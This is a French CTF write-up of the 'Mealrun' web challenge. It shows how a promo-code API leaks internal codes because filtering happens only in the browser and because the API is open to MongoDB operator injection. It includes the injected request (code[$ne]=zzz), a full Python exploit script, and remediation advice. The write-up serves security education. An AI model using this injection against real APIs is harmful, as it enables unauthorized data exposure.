---
title: "Hack The Holidays CTF 2026 : Mealrun (Web, Injection NoSQL)"
description: "Des codes promo internes que seul le navigateur prenait la peine de cacher."
date: 2026-12-28 20:30:00 +0000
categories: [Writeups, Hack The Holidays CTF 2026]
hidden: true
tags: [ctf, hacktheholidays, web, nosql-injection, mongodb]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | [Hack The Holidays CTF 2026](https://peshawarpentesters.org/) |
| **Catégorie** | Web / Injection NoSQL + filtrage côté client |
| **Difficulté** | Medium (150 pts) |
| **Plateforme** | WebVerse Labs |
| **Flag** | `WEBVERSE{8738a3f0320d4fe9a17372813f392272}` |
| **Résolu par** | **0xR3v3ng3r** |

---

### Injection d'opérateur MongoDB, par-dessus un filtre côté client

**Présentation.** Mealrun est une app de livraison de repas locale avec un champ de code promo. Un « code promo » implique une recherche en base sur une valeur qu'on fournit, un candidat pour une injection (SQL ou NoSQL) et pour une fuite de codes non publics.

**Reconnaissance.** En lisant le JavaScript du panier (`checkout.js`), on voit comment le code promo est vérifié :

```js
const res = await fetch('/api/promo?code=' + encodeURIComponent(code));
const promos = (await res.json()).filter(p => p.scope === "public");  // filtre COTE CLIENT
```

![La logique du front](/assets/img/posts/hack-the-holidays-2026/mealrun/fig1_front.png){: .shadow .rounded-10 }

Deux observations déterminantes : l'API `GET /api/promo?code=...` renvoie une liste, et le filtre `scope === "public"` est appliqué côté client, donc c'est le navigateur qui jette les promos non publiques. Le serveur renvoie tout ce qui matche, y compris d'éventuels promos internes. Autrement dit, si je parle directement à l'API (sans passer par le front), je récupère aussi ce que l'UI me cache.

**La vulnérabilité : injection d'opérateur NoSQL.** Le paramètre `code` est inséré tel quel dans une requête MongoDB du type `db.promos.find({ code: <code> })`. Avec un body/query parser qui accepte les tableaux et objets (très courant en Node/Express), on peut transformer `code` en objet d'opérateur Mongo depuis la query string :

```
/api/promo?code[$ne]=zzz      ->   db.promos.find({ code: { $ne: "zzz" } })
```

`$ne` signifie « différent de ». `code != "zzz"` est vrai pour tous les promos, donc la requête renvoie l'intégralité de la collection, filtre client contourné (on tape l'API en direct). C'est une injection NoSQL (CWE-943).

**Exploitation.** On interroge l'API avec l'opérateur injecté :

```
GET /api/promo?code[$ne]=zzz
```

La réponse liste tous les promos, dont un promo interne (`scope` différent de `public`), par exemple `MR-SETTLE-OPS`, qui porte un champ sensible `ledgerKey` contenant le flag.

![Injection NoSQL -> promo interne](/assets/img/posts/hack-the-holidays-2026/mealrun/fig2_flag.png){: .shadow .rounded-10 }

**Flag :** `WEBVERSE{8738a3f0320d4fe9a17372813f392272}`

### Exploit final (script A vers Z)

`exploit.py` envoie `GET /api/promo?code[$ne]=zzz`, parse la liste complète des promos et extrait le flag du promo interne (champ `ledgerKey`).

```bash
python exploit.py https://<instance>.mystery-challenges.webverselabs-pro.com
```

{% raw %}
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Exploit A-Z - Challenge "Mealrun" (Hack The Holiday's 2026, MEDIUM, 150 pts)
----------------------------------------------------------------------------
Livraison de repas. La recherche de code promo appelle :
   GET /api/promo?code=<X>
Le FRONT ne garde que les promos dont scope==="public", mais l'API renvoie
TOUT ce qui matche. Le backend passe `code` directement dans une requete
Mongo -> injection d'operateur NoSQL : code[$ne]=zzz matche TOUS les promos,
y compris un promo INTERNE dont le champ ledgerKey contient le flag.

Usage : python exploit.py https://<instance>...
"""
import sys, json, re, requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost"

def main():
    # Injection d'operateur NoSQL : code[$ne]=zzz  ->  "code != 'zzz'"  (tout)
    r = requests.get(BASE + "/api/promo", params={"code[$ne]": "zzz"}, timeout=20)
    print("[*] /api/promo?code[$ne]=zzz ->", r.status_code)
    try:
        data = r.json()
    except Exception:
        print(r.text[:500]); return
    blob = json.dumps(data, indent=2)
    print(blob[:1500])

    # le flag est dans un promo interne (scope != public), champ ledgerKey
    m = re.search(r"WEBVERSE\{[^}]+\}", blob)
    print("\n[+] FLAG :", m.group(0) if m else "(chercher le promo interne / ledgerKey)")

if __name__ == "__main__":
    main()
```
{% endraw %}

### Analyse

**Le chemin d'attaque de A à Z.** Le front récupère les promos via `/api/promo?code=...` puis filtre côté client sur `scope === "public"`. En parlant directement à l'API on contourne déjà ce filtre, et surtout le paramètre `code` est injectable : en envoyant `code[$ne]=zzz`, il est interprété comme l'opérateur Mongo `{ $ne: "zzz" }`, ce qui matche tous les promos. La réponse inclut alors un promo interne dont le champ `ledgerKey` contient le flag.

**La logique derrière le challenge.** Deux fautes se combinent. D'abord, un contrôle de sécurité placé côté client : filtrer les données sensibles dans le navigateur ne protège rien, car l'attaquant parle directement à l'API, la règle d'or étant « never trust the client ». Ensuite, une injection NoSQL (CWE-943) rendue possible parce que la valeur `code` issue de la query string est insérée dans la requête Mongo sans typage ni validation : un parser permissif laisse l'attaquant promouvoir une chaîne en objet d'opérateur (`$ne`, `$gt`, `$regex`). Le résultat est une fuite massive de données (ici des promos internes et leurs clés). Le secret a par ailleurs été rangé dans un champ de données retourné par l'API, ce qui le rend trivialement exfiltrable dès que la requête fuit.

**Comment corriger les failles.** Il faut d'abord appliquer le filtrage côté serveur : l'API ne doit jamais renvoyer de promos non publics à un client anonyme, le `scope === "public"` doit être une clause de la requête serveur, pas un filtre navigateur. Ensuite, se prémunir de l'injection NoSQL : valider et typer les entrées (forcer `code` à être une chaîne, rejeter les objets/tableaux), utiliser des options comme `mongo-sanitize` qui suppriment les clés commençant par `$`, et construire les requêtes avec des valeurs strictement scalaires. Enfin, ne pas stocker de secret (`ledgerKey`/flag) dans un document métier exposé par une API de recherche : les secrets doivent vivre dans un stockage séparé, jamais sérialisés dans une réponse publique.

---

*Challenge résolu par **0xR3v3ng3r***
